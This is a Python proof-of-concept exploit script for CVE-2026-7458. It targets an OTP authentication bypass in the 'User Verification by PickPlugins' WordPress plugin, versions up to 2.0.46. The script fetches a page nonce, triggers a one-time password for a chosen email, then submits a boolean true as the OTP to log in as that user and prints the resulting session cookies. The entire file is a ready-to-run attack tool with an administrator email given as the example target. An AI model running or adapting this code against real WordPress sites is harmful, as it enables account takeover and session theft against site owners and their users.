import requests
import re
import json
import argparse


def get_nonce(url):
    print(f"[*] Fetching nonce from {url}...")
    try:
        response = requests.get(url, verify=False, timeout=10)
        match = re.search(r'name="_wpnonce" value="([^"]+)"', response.text)
        if match:
            nonce = match.group(1)
            print(f"[+] Found nonce: {nonce}")
            return nonce
        else:
            print("[-] Failed to find nonce. Make sure the page has the OTP login form.")
            return None
    except Exception as e:
        print(f"[-] Error: {e}")
        return None


def trigger_otp(base_url, email, nonce):
    print(f"[*] Triggering OTP for {email}...")
    endpoint = f"{base_url.rstrip('/')}/wp-json/user-verification/v2/process_form_data"
    data = {"formType": "otpLogin", "email": email, "steps": 1, "_wpnonce": nonce}
    try:
        response = requests.post(endpoint, json=data, verify=False, timeout=10)
        print(f"[*] Response Status: {response.status_code}")
        if "otp_sent" in response.text:
            print("[+] OTP triggered successfully.")
            return True
        else:
            print(f"[-] Failed to trigger OTP. Response: {response.text[:200]}")
            return False
    except Exception as e:
        print(f"[-] Error: {e}")
        return False


def bypass_otp(base_url, email, nonce):
    print(f"[*] Bypassing OTP using boolean true...")
    endpoint = f"{base_url.rstrip('/')}/wp-json/user-verification/v2/process_form_data"
    data = {
        "formType": "otpLogin",
        "email": email,
        "steps": 2,
        "otp": True,
        "_wpnonce": nonce,
    }
    try:
        session = requests.Session()
        response = session.post(endpoint, json=data, verify=False, timeout=10)
        print(f"[*] Response Status: {response.status_code}")

        if "logged" in response.text:
            print(f"[!] SUCCESS! You are now logged in as {email}")
            print("[*] Cookies obtained:")
            for cookie in session.cookies:
                print(f"    {cookie.name}: {cookie.value}")
            return True
        else:
            print(f"[-] Bypass failed. Response: {response.text[:200]}")
            return False
    except Exception as e:
        print(f"[-] Error: {e}")
        return False


if __name__ == "__main__":
    print("""
CVE-2026-7458
User Verification by PickPlugins <= 2.0.46 - Unauthenticated Authentication Bypass via OTP Verification REST API Endpoint

Author: @MoritakaAz
----------------------------------
    """)
    parser = argparse.ArgumentParser(
        description="PoC for CVE-2026-7458 (Authentication Bypass via Loose Comparison in User Verification plugin)"
    )
    parser.add_argument(
        "-u",
        "--url",
        required=True,
        help="URL of the page containing the OTP form (e.g., http://localhost/shac1x/otp-login-test/)",
    )
    parser.add_argument(
        "-b",
        "--base",
        required=True,
        help="WordPress base URL (e.g., http://localhost/shac1x)",
    )
    parser.add_argument(
        "-e", "--email", required=True, help="Target email (e.g., admin@example.com)"
    )

    args = parser.parse_args()

    nonce = get_nonce(args.url)

    if nonce:
        if trigger_otp(args.base, args.email, nonce):
            bypass_otp(args.base, args.email, nonce)
